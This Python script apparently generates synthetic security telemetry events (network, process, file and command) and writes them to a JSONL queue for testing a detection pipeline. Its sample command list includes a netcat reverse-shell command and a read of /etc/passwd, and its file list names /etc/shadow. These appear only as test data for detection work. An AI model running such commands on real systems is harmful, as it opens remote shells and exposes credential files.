from __future__ import annotations

import base64
import json
import logging
import os
import random
import sys
import time
import uuid
from datetime import datetime, timezone
from pathlib import Path

from shared.event_schema import EventSource, EventType, TelemetryEvent

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[logging.StreamHandler(sys.stdout)],
)
logger = logging.getLogger("test_generator")

QUEUE_DIR = Path(os.getenv("QUEUE_DIR", "/shared/events"))
TEST_RAW_FILE = QUEUE_DIR / "raw_test.jsonl"
INTERVAL = float(os.getenv("TEST_GEN_INTERVAL", "2.0"))


def generate_network_event() -> TelemetryEvent:
    ip_list = ["192.168.1.10", "10.0.0.15", "172.16.0.42", "192.168.1.105"]
    ports = [80, 443, 22, 8080, 3306]
    payload = f"test-payload-{random.randint(1000, 9999)}"

    return TelemetryEvent(
        event_id=f"test-net-{uuid.uuid4()}",
        timestamp=datetime.now(timezone.utc),
        source=EventSource.TEST_GENERATOR,
        event_type=EventType.NETWORK_ACTIVITY,
        sensor_id="test-sensor-01",
        host_id="test-host",
        source_ip=random.choice(ip_list),
        destination_ip="192.168.1.1",
        source_port=random.randint(30000, 60000),
        destination_port=random.choice(ports),
        protocol=random.choice(["TCP", "UDP"]),
        packet_size_bytes=random.randint(64, 1500),
        payload_sample_b64=base64.b64encode(payload.encode()).decode(),
        attributes={"generator": "test_generator"},
    )


def generate_process_event() -> TelemetryEvent:
    processes = [("curl", 1234), ("python", 5678), ("bash", 9101), ("nginx", 1122)]
    proc_name, pid = random.choice(processes)

    return TelemetryEvent(
        event_id=f"test-proc-{uuid.uuid4()}",
        timestamp=datetime.now(timezone.utc),
        source=EventSource.TEST_GENERATOR,
        event_type=EventType.PROCESS_START,
        sensor_id="test-sensor-01",
        host_id="test-host",
        process_name=proc_name,
        process_pid=pid,
        command=f"{proc_name} --config /etc/{proc_name}.conf",
        attributes={"ppid": 1000, "cpu_percent": round(random.uniform(1.0, 45.0), 2)},
    )


def generate_file_event() -> TelemetryEvent:
    files = ["/etc/shadow", "/var/log/syslog", "/tmp/exploit.sh", "/home/user/.bashrc"]

    return TelemetryEvent(
        event_id=f"test-file-{uuid.uuid4()}",
        timestamp=datetime.now(timezone.utc),
        source=EventSource.TEST_GENERATOR,
        event_type=EventType.FILE_MODIFICATION,
        sensor_id="test-sensor-01",
        host_id="test-host",
        process_name="bash",
        process_pid=9101,
        file_path=random.choice(files),
        attributes={"action": "modified", "bytes_written": random.randint(128, 4096)},
    )


def generate_command_event() -> TelemetryEvent:
    commands = ["cat /etc/passwd", "whoami", "uname -a", "nc -e /bin/sh 10.0.0.1 4444"]

    return TelemetryEvent(
        event_id=f"test-cmd-{uuid.uuid4()}",
        timestamp=datetime.now(timezone.utc),
        source=EventSource.TEST_GENERATOR,
        event_type=EventType.COMMAND_EXECUTION,
        sensor_id="test-sensor-01",
        host_id="test-host",
        process_name="bash",
        process_pid=9101,
        command=random.choice(commands),
        attributes={"shell": "/bin/bash"},
    )


def write_test_event(event: TelemetryEvent) -> None:
    QUEUE_DIR.mkdir(parents=True, exist_ok=True)
    with TEST_RAW_FILE.open("a", encoding="utf-8") as handle:
        handle.write(event.model_dump_json() + "\n")
        handle.flush()
        os.fsync(handle.fileno())


def run_generator() -> None:
    logger.info(f"Starting Test Generator: output={TEST_RAW_FILE}, interval={INTERVAL}s...")
    generators = [
        generate_network_event,
        generate_process_event,
        generate_file_event,
        generate_command_event,
    ]

    while True:
        gen_fn = random.choice(generators)
        event = gen_fn()
        try:
            write_test_event(event)
            logger.info(f"Generated test event: id={event.event_id} type={event.event_type.value}")
        except Exception as exc:
            logger.error(f"Failed to write test event: {exc}")

        time.sleep(INTERVAL)


if __name__ == "__main__":
    run_generator()
